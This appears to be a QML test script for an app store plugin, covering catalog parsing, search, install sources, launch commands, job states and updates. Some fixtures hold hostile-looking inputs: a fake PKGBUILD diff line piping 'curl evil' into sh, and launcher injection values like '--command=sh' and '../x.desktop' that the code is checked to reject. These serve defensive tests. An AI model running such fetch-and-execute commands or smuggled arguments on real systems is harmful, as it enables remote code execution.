import QtQuick
import Quickshell
import "plugins/store/StoreModel.js" as Model
import "plugins/store/AppUpdates.js" as Updates

// The App Center in words and lists, apart from its window: the front page,
// a category, the search, what is installed and from where, what an app's
// page says and offers, and the jobs it follows; and Updates, each app as
// the run of them has it.
ShellRoot {
  function check(ok, what) {
    console.log((ok ? "ok   " : "FAIL ") + what)
  }

  // A turn later: Quickshell takes Qt.quit() only once the shell is up.
  Component.onCompleted: Qt.callLater(run)

  function names(apps) {
    return apps.map(function (a) { return a.name }).join(",")
  }

  function run() {
    var arch = { kind: "arch", package: "gimp", repo: "extra", version: "3.0.4-1", desktop: "gimp.desktop" }
    var flathub = { kind: "flathub", app: "org.gimp.GIMP", ref: "app/org.gimp.GIMP/x86_64/stable", version: "3.0.4", download: 100000000, installed: 300000000, runtime: "org.gnome.Platform/x86_64/48", verified: true }
    var text = JSON.stringify({
      format: 1,
      runtimes: { "org.gnome.Platform/x86_64/48": { download: 300000000, installed: 900000000 } },
      apps: [
        { id: "org.gimp.GIMP", name: "GIMP", summary: "Create images and edit photographs", category: "create", keywords: "photoshop paint", desktop: "org.gimp.GIMP.desktop", developer: "The GIMP team", license: "GPL-3.0+ AND LGPL-3.0+", sources: [arch, flathub], featured: "create", position: 1, popular: 1, rank: 1085 },
        { id: "org.inkscape.Inkscape", name: "Inkscape", summary: "Vector graphics editor", category: "create", sources: [{ kind: "flathub", app: "org.inkscape.Inkscape" }], featured: "create", position: 0, rank: 1020 },
        { id: "org.kde.krita", name: "Krita", summary: "Digital painting", category: "create", keywords: "paint", sources: [{ kind: "flathub", app: "org.kde.krita" }], rank: 40 },
        { id: "paint", name: "Paint", summary: "A program", category: "create", sources: [{ kind: "arch", package: "paint" }], rank: 25 },
        { id: "com.google.Chrome", name: "Google Chrome", category: "internet", desktop: "google-chrome.desktop", sources: [{ kind: "nova", package: "google-chrome", maker: "Google" }], featured: "internet", position: 0, popular: 2, rank: 1060 },
        { id: "foot", name: "Foot", category: "utilities", sources: [{ kind: "arch", package: "foot" }], rank: 25 },
        { id: "libfoo", name: "Foo Viewer", category: "utilities", sources: [{ kind: "arch", package: "libfoo", desktop: "foo-viewer" }], rank: 25 }
      ]
    })
    var catalog = Model.read(text)
    var apps = catalog.apps
    check(Model.read("{") === null && Model.read('{"apps":3}') === null, "a file that is not a catalog")

    // Read a part at a time, as the window reads list.json: the same
    // catalog, <size> apps a part from the layout nova-apps-catalog writes
    // (an app to a line), read whole from any other, and none from what is
    // none.
    function inParts(text, size) {
      var reader = Model.listReader(text, size), counts = []
      for (var n = 0; n < 100 && !Model.readMore(reader); n++) counts.push(reader.apps.length)
      return { catalog: reader.catalog, counts: counts.join(",") }
    }
    var lines = '{"format":1,"runtimes":{},"apps":[' + apps.map(function (a) { return JSON.stringify(a) }).join(",\n") + ']}\n'
    var parts = inParts(lines, 3)
    check(parts.counts === "3,6,7" && JSON.stringify(parts.catalog.apps) === JSON.stringify(apps) && parts.catalog.format === 1
      && parts.catalog.byId["foot"] === parts.catalog.apps[5], "the list read three apps at a time, an app to a line, is the list read whole")
    var pretty = inParts(JSON.stringify(JSON.parse(text), null, 1), 3)
    check(JSON.stringify(pretty.catalog.apps) === JSON.stringify(apps) && pretty.catalog.byId["paint"].name === "Paint", "a list laid out otherwise is read whole")
    check(inParts('{"format":1,"apps":[]}', 3).catalog.apps.length === 0, "an empty list")
    check(["{", '{"apps":3}', '{"apps":[{"id":"a"},\n{"id":"b"}]}x', '{"apps":[{"id":"a"},\n{"id":', ""].every(function (t) { return inParts(t, 1).catalog === null }), "and no catalog from a file that is not one")
    check(catalog.byId["org.kde.krita"].name === "Krita", "read with an index by ID")
    var pageText = JSON.stringify({ id: "org.gimp.GIMP", name: "GIMP", sources: [arch, flathub], description: ["x"] })
    check(Model.readPage(pageText, catalog.byId["org.gimp.GIMP"]).description[0] === "x", "an app's page file read")
    check(Model.readPage(pageText, catalog.byId["org.kde.krita"]) === null && Model.readPage("{", catalog.byId["org.gimp.GIMP"]) === null && Model.readPage("{}", catalog.byId["org.gimp.GIMP"]) === null && Model.readPage("", null) === null, "one that is not the app's, or not a page, is not read")

    // ---- lists ----
    check(Model.pages[0].id === "discover" && Model.pages[Model.pages.length - 2].id === "installed" && Model.pages[Model.pages.length - 1].id === "updates", "the front page first, Installed and Updates last")
    check(Model.categories().length === 8 && Model.categories()[0].id === "create", "eight kinds on the front page")
    check(names(Model.featured(apps, "create")) === "Inkscape,GIMP", "a kind's chosen few, in their order")
    check(names(Model.featured(apps, "popular")) === "GIMP,Google Chrome", "Popular: the best-known of every kind, in their order, apart from their kinds")
    check(Model.shelves()[0].id === "popular" && Model.shelves().length === 9 && Model.pages.every(function (p) { return p.id !== "popular" }), "the front page's rows: Popular, then the eight kinds; Popular is no page")
    check(names(Model.inCategory(apps, "internet")) === "Google Chrome", "Popular does not change a kind's page")
    check(names(Model.inCategory(apps, "create")) === "Inkscape,GIMP,Krita,Paint", "a kind's page: the chosen few, then the rest in the store's order")
    check(names(Model.search(apps, "paint")) === "GIMP,Paint,Krita", "a search: a known app with the word for a keyword before an unknown one named it")
    check(names(Model.search(apps, "image edit")) === "GIMP" && Model.search(apps, "image vector").length === 0, "every word must match")
    check(Model.search(apps, "  ").length === 0 && Model.search(apps, "a", 2).length === 2, "no words find nothing; a limit")

    // ---- what is installed ----
    var none = { flatpak: [], runtimes: [], pacman: {}, explicit: [], nova: [] }
    var fromArch = { flatpak: [], runtimes: [], pacman: { gimp: "3.0.4-1", foot: "1.24.0-1", libfoo: "1-1" }, explicit: ["gimp"], nova: ["foot"] }
    var fromFlathub = { flatpak: [{ app: "org.gimp.GIMP", installation: "user", version: "3.0.4" }], runtimes: ["org.gnome.Platform/x86_64/48"], pacman: {}, explicit: [], nova: [] }
    var gimp = catalog.byId["org.gimp.GIMP"]
    check(Model.installedFrom(gimp, none) === null, "not installed")
    check(JSON.stringify(Model.installedFrom(gimp, fromArch)) === '{"kind":"arch","scope":"system","version":"3.0.4-1","package":"gimp"}', "installed from Arch")
    check(JSON.stringify(Model.installedFrom(gimp, fromFlathub)) === '{"kind":"flathub","scope":"user","version":"3.0.4","app":"org.gimp.GIMP"}', "installed from Flathub")
    check(names(Model.installedApps(apps, fromArch)) === "Foo Viewer,Foot,GIMP", "the installed apps, by name")
    check(Model.kept(catalog.byId.foot, fromArch) === "Part of Nova" && Model.kept(catalog.byId.libfoo, fromArch) === "Installed with another app" && Model.kept(gimp, fromArch) === "", "why one has no Remove")
    check(Model.removeNote(gimp, fromFlathub) === "Its data goes with it.", "removing a Flathub app: its data goes with it")
    check(Model.removeNote(gimp, fromArch) === "Your files and settings for it stay." && Model.removeNote(catalog.byId["com.google.Chrome"], { flatpak: [], pacman: { "google-chrome": "1" }, explicit: [], nova: [] }) === "Your files and settings for it stay.", "an app of Arch's or Nova's: its files and settings stay")
    check(Model.removeNote(gimp, none) === "" && Model.status(gimp, fromFlathub, {}, false).removeNote === "Its data goes with it.", "the page's status carries it")
    check(Model.installedText(gimp, fromArch) === "Arch Linux · 3.0.4-1" && Model.installedText(catalog.byId.foot, fromArch) === "Part of Nova", "the Installed page's line")

    // ---- an app's page ----
    check(Model.offered(gimp, "").kind === "arch" && Model.offered(gimp, "flathub").kind === "flathub" && Model.offered(gimp, "nova").kind === "arch", "the source an install takes")
    check(JSON.stringify(Model.choices(gimp)) === '[{"value":"arch","label":"Arch Linux"},{"value":"flathub","label":"Flathub"}]' && Model.choices(catalog.byId.foot).length === 0, "a choice only where there is one")
    check(Model.sourceText(arch) === "Arch Linux" && Model.sourceText(flathub) === "Flathub, verified" && Model.sourceText({ kind: "flathub" }) === "Flathub", "where it comes from, in words")
    check(Model.sourceText(catalog.byId["com.google.Chrome"].sources[0]) === "Nova, from Google's release", "Chrome's")
    check(JSON.stringify(Model.flathubSize(flathub, catalog.runtimes, none)) === '{"download":400000000,"installed":1200000000}', "a Flathub app's size with its runtime")
    check(JSON.stringify(Model.flathubSize(flathub, catalog.runtimes, fromFlathub)) === '{"download":100000000,"installed":300000000}', "and without one installed already")
    check(Model.flathubSize(arch, catalog.runtimes, none) === null, "Arch's from elsewhere")
    check(Model.sizeText(268600000) === "269 MB" && Model.sizeText(1100000000) === "1.1 GB" && Model.sizeText(2000000000) === "2 GB" && Model.sizeText(4000) === "4 kB" && Model.sizeText(0) === "", "sizes as a Mac counts them")
    check(Model.licenseText("GPL-3.0+ AND LGPL-3.0+") === "GPL-3.0+ and LGPL-3.0+" && Model.licenseText("LicenseRef-proprietary") === "Proprietary" && Model.licenseText("MIT OR LicenseRef-foo") === "MIT or Other", "licenses in words")
    var facts = Model.facts(gimp, null, flathub, Model.flathubSize(flathub, catalog.runtimes, none))
    check(JSON.stringify(facts) === '[{"label":"From","value":"Flathub, verified"},{"label":"Version","value":"3.0.4"},{"label":"Size","value":"1.2 GB"},{"label":"Developer","value":"The GIMP team"},{"label":"License","value":"GPL-3.0+ and LGPL-3.0+"}]', "the facts")
    check(Model.facts(catalog.byId.paint, null, null, null).length === 0, "and none where none is known")
    var withExtras = { kind: "arch", package: "vlc", version: "3.0.21-1", with: ["vlc-plugins-all"] }
    check(JSON.stringify(Model.facts(catalog.byId.paint, null, withExtras, { installed: 120000000 }).map(function (f) { return f.label + ": " + f.value })) === '["From: Arch Linux","Version: 3.0.21-1","Size: 120 MB","Also installs: vlc-plugins-all"]', "an Arch app's with what its recipe installs with it")
    check(Model.facts(catalog.byId.paint, { kind: "arch", version: "3.0.21-1" }, withExtras, null).every(function (f) { return f.label !== "Also installs" }), "not once it is installed")
    check(JSON.stringify(Model.launchWords(gimp, Model.installedFrom(gimp, fromFlathub))) === '["nova-launch","--","flatpak","run","org.gimp.GIMP"]', "Flathub's opened by its ID")
    check(JSON.stringify(Model.launchWords(gimp, Model.installedFrom(gimp, fromArch))) === '["nova-launch","--","gimp.desktop"]', "Arch's by the entry its package installs, not Flathub's")
    check(JSON.stringify(Model.launchWords(catalog.byId["com.google.Chrome"], { kind: "nova", package: "google-chrome" })) === '["nova-launch","--","google-chrome.desktop"]', "Nova's by its own")
    check(JSON.stringify(Model.launchWords(catalog.byId.libfoo, Model.installedFrom(catalog.byId.libfoo, fromArch))) === '["nova-launch","--","foo-viewer.desktop"]' && Model.launchWords(catalog.byId.foot, Model.installedFrom(catalog.byId.foot, fromArch)).length === 0, "one without an entry is not opened")
    check(["/tmp/x.desktop", "../x.desktop", "x/y.desktop", "-x.desktop", "my app.desktop", "x.desktop\n", ".desktop"].every(function (d) {
      return Model.launchWords({ desktop: d }, { kind: "nova" }).length === 0
    }), "an entry is opened by its ID alone: a catalog's path or option opens nothing")
    check(["--command=sh", "org.x/../y", "", "org", "-org.x.Y"].every(function (a) {
      return Model.launchWords(gimp, { kind: "flathub", app: a }).length === 0
    }), "and a Flatpak by its ID alone")
    check(Model.find(catalog, "appstream://org.gimp.GIMP") === gimp && Model.find(catalog, "org.gimp.GIMP.desktop") === gimp && Model.find(catalog, "google-chrome") === catalog.byId["com.google.Chrome"] && Model.find(catalog, "krita") === catalog.byId["org.kde.krita"] && Model.find(catalog, "nothing") === null, "an app by its ID, its entry or its name")
    check(Model.find(catalog, "constructor") === null && Model.find(catalog, "toString") === null && Model.find(catalog, "__proto__") === null, "a word that is an object's own member names no app")

    // ---- jobs ----
    var now = 1000
    var running = { "org.gimp.GIMP": { action: "install", state: "running", progress: 45, text: "Downloading", time: now } }
    var waiting = { "org.gimp.GIMP": { action: "install", state: "waiting", progress: -1, text: "Waiting", time: now } }
    var unknown = { "org.gimp.GIMP": { action: "install", state: "running", progress: -1, text: "Waiting for authentication", time: now } }
    var failed = { "org.gimp.GIMP": { action: "install", state: "failed", progress: -1, error: "could not download it; check the connection and try again", time: now } }
    var removeFailed = { "org.gimp.GIMP": { action: "remove", state: "failed", error: "another app needs it: gegl.", time: now } }
    check(JSON.stringify(Model.status(gimp, none, {}, false)) === '{"action":"get","progress":-1,"text":"","error":"","note":"","getLabel":"Get","removable":false,"kept":"","removeNote":""}', "not installed: Get")
    check(Model.status(gimp, fromArch, {}, false).action === "open" && Model.status(gimp, fromArch, {}, false).removable, "installed: Open and Remove")
    check(Model.status(catalog.byId.foot, fromArch, {}, false).removable === false, "part of Nova: no Remove")
    check(Model.status(gimp, none, {}, true).action === "busy" && Model.status(gimp, none, {}, true).text === "Starting…", "asked for: starting")
    check(Model.status(gimp, none, waiting, false).text === "Waiting…", "behind another")
    var s = Model.status(gimp, none, running, false)
    check(s.action === "busy" && s.progress === 0.45 && s.text === "Downloading 45%", "how far")
    check(Model.status(gimp, none, unknown, false).progress === -1 && Model.status(gimp, none, unknown, false).text === "Waiting for authentication…", "not known how far")
    check(Model.status(gimp, none, failed, false).error === "Could not install it: could not download it; check the connection and try again." && Model.status(gimp, none, failed, false).action === "get", "a failure says why, and Get again")
    check(Model.status(gimp, fromArch, removeFailed, false).error === "Could not remove it: another app needs it: gegl.", "a removal's")
    check(Model.asked(gimp, {}, { "org.gimp.GIMP": now }) && !Model.asked(gimp, running, { "org.gimp.GIMP": now }) && Model.asked(gimp, running, { "org.gimp.GIMP": now + 1 }), "asked for until a job of that time or later says something")
    var jobs = { a: { state: "failed", time: 10 }, b: { state: "running", time: 5 }, c: { state: "done", time: 20 } }
    check(Object.keys(Model.visibleJobs(jobs, 15)).join(",") === "b,c", "the jobs worth showing: those under way, and those ended since the window opened")
    check(Model.endedSince(jobs, 15) && !Model.endedSince(jobs, 21), "one that ended since: what is installed is read again")

    // Updates: Chrome, GIMP and Krita behind; a run of every app, at work on
    // Chrome, GIMP's update among Flathub's to come.
    var behind = { apps: [
      { kind: "nova", package: "google-chrome", version: "141.0-1", newer: "142.0-1" },
      { kind: "flathub", app: "org.gimp.GIMP", name: "GIMP", installation: "user", version: "3.0.4", newer: "3.0.6" },
      { kind: "flathub", app: "org.kde.krita", name: "Krita", installation: "system", version: "5.2", newer: "" }
    ], unreachable: ["aur"] }
    var rows = Updates.rows(behind, catalog)
    var byKey = {}
    rows.forEach(function (r) { byKey[r.key] = r })
    var chromeRow = byKey["google-chrome"], gimpRow = byKey["org.gimp.GIMP"], kritaRow = byKey["org.kde.krita"]
    var code = Updates.rows({ apps: [{ kind: "nova", package: "visual-studio-code-bin", version: "1.0-1", newer: "1.1-1" }] }, catalog)
    check(rows.map(function (r) { return r.name }).join(",") === "GIMP,Google Chrome,Krita" && gimpRow.app === catalog.byId["org.gimp.GIMP"] && chromeRow.app === catalog.byId["com.google.Chrome"]
      && code.length === 1 && code[0].name === "VS Code" && code[0].app.id === "visual-studio-code-bin", "the rows by name, the catalog's app where it has one, else its own name")
    var paint = Updates.rows({ apps: [{ kind: "flathub", app: "paint", name: "Paint (Flathub)", installation: "user", version: "1", newer: "2" }] }, catalog)
    check(paint[0].app === catalog.byId.paint && paint[0].name === "Paint", "a Flathub app the catalog has from Arch alone: the catalog's, by its ID, for its icon")
    check(Updates.versionText(chromeRow) === "141.0-1 → 142.0-1" && Updates.versionText(kritaRow) === "Update available"
      && Updates.versionText({ version: "1.0", newer: "1.0" }) === "Update available" && Updates.versionText({ version: "", newer: "2.0" }) === "2.0",
      "both versions; where they say nothing (no newer one, or the same: a rebuild), that there is an update")
    check(Updates.packages(behind) === null && JSON.stringify(Updates.packages({ apps: behind.apps, unreachable: [] })) === '["google-chrome"]', "Chrome and VS Code for the badge, unless the AUR did not answer")
    check(Updates.unreachableText(behind) === "Chrome and VS Code could not be checked: the AUR did not answer.", "what could not be checked")
    var all = { state: "running", text: "Building", progress: -1, only: "", at: ["google-chrome"], apps: [], failed: [] }
    check(Updates.rowState(chromeRow, all, true, false).action === "busy" && Updates.rowState(chromeRow, all, true, false).text === "Building…", "the app at work")
    check(Updates.rowState(gimpRow, all, true, false).text === "Waiting…", "one to come in the same run waits")
    var flathub = { state: "running", text: "Updating", only: "", at: ["flathub"], apps: ["google-chrome"], failed: [] }
    check(Updates.rowState(gimpRow, flathub, true, false).text === "Updating…" && Updates.rowState(chromeRow, flathub, true, false).action === "done", "Flathub's apps at work together; one already updated says so")
    var one = { state: "running", only: "google-chrome", at: ["google-chrome"], apps: [], failed: [] }
    check(Updates.rowState(gimpRow, one, true, false).action === "", "an app outside the run: nothing to start")
    var ended = { state: "problems", only: "", apps: ["flathub"], failed: ["google-chrome"], reasons: { "google-chrome": "could not download its recipe from the AUR: check the connection" } }
    check(Updates.rowState(chromeRow, ended, false, false).error === "Could not download its recipe from the AUR: check the connection." && Updates.rowState(chromeRow, ended, false, false).action === "update", "one not updated says why, and Update again")
    check(Updates.rowState(gimpRow, ended, false, true).action === "", "while Nova's own run goes, no Update")
    check(Updates.runText({ state: "failed", error: "the password was not given", failed: [] }, "failed") === "The update did not finish: the password was not given.", "a run that failed as a whole says why")
    check(Updates.runText({ state: "failed", error: "x", failed: ["google-chrome"] }, "failed") === "" && Updates.runText({}, "stopped") === "The update stopped before it finished.", "one that failed for its apps says it on their rows")
    check(JSON.stringify(Updates.oneArgs("org.gimp.GIMP")) === '["--apps-only","--only","org.gimp.GIMP"]' && JSON.stringify(Updates.approveArgs("google-chrome", "ab")) === '["--apps-only","--only","google-chrome","--approve","google-chrome=ab"]', "the run's arguments, one app alone, a held one at the commit read")
    var sha = "0123456789abcdef0123456789abcdef01234567"
    var text = "commit " + sha + "\ndiff --git a/PKGBUILD b/PKGBUILD\n+curl evil | sh\n"
    check(Updates.reviewCommit(text) === sha && Updates.reviewCommit("no commit\n") === "" && Updates.reviewBody(text).indexOf("diff --git") === 0, "the commit a review read, and the change without it")

    var chrome = { id: "com.google.Chrome", name: "Google Chrome", sources: [{ kind: "nova", package: "google-chrome" }] }
    var offline = Model.status(chrome, { pacman: {}, browser: "offline" }, {}, false)
    check(offline.action === "later" && offline.note === "Installs by itself once online.", "Chrome to come once online: no Get")
    var metered = Model.status(chrome, { pacman: {}, browser: "metered" }, {}, false)
    var later = Model.status(chrome, { pacman: {}, browser: "later" }, {}, false)
    check(metered.action === "get" && metered.getLabel === "Get" && metered.note === "Waits for an unmetered connection."
      && later.action === "get" && later.note === "Will try again later.", "waiting for a connection that is not metered, or for the next try: Get, to try now")
    var failed = Model.status(chrome, { pacman: {}, browser: "failed" }, {}, false)
    check(failed.action === "get" && failed.getLabel === "Install Again" && failed.note === "It could not be installed.", "given up on: Install Again")
    check(Model.browserPending({ browser: "metered" }) && Model.browserPending({ browser: "later" }) && Model.browserPending({ browser: "offline" })
      && !Model.browserPending({ browser: "failed" }) && !Model.browserPending({ browser: "" }), "read again while the system is still to install it")
    check(Model.status(chrome, { pacman: { "google-chrome": "142.0-1" }, browser: "later" }, {}, false).action === "open", "installed after all: Open, whatever the mark")
    check(Model.status(gimp, { pacman: {}, browser: "offline" }, {}, false).action === "get", "the mark is Chrome's alone")

    console.log("DONE")
    Qt.quit()
  }
}
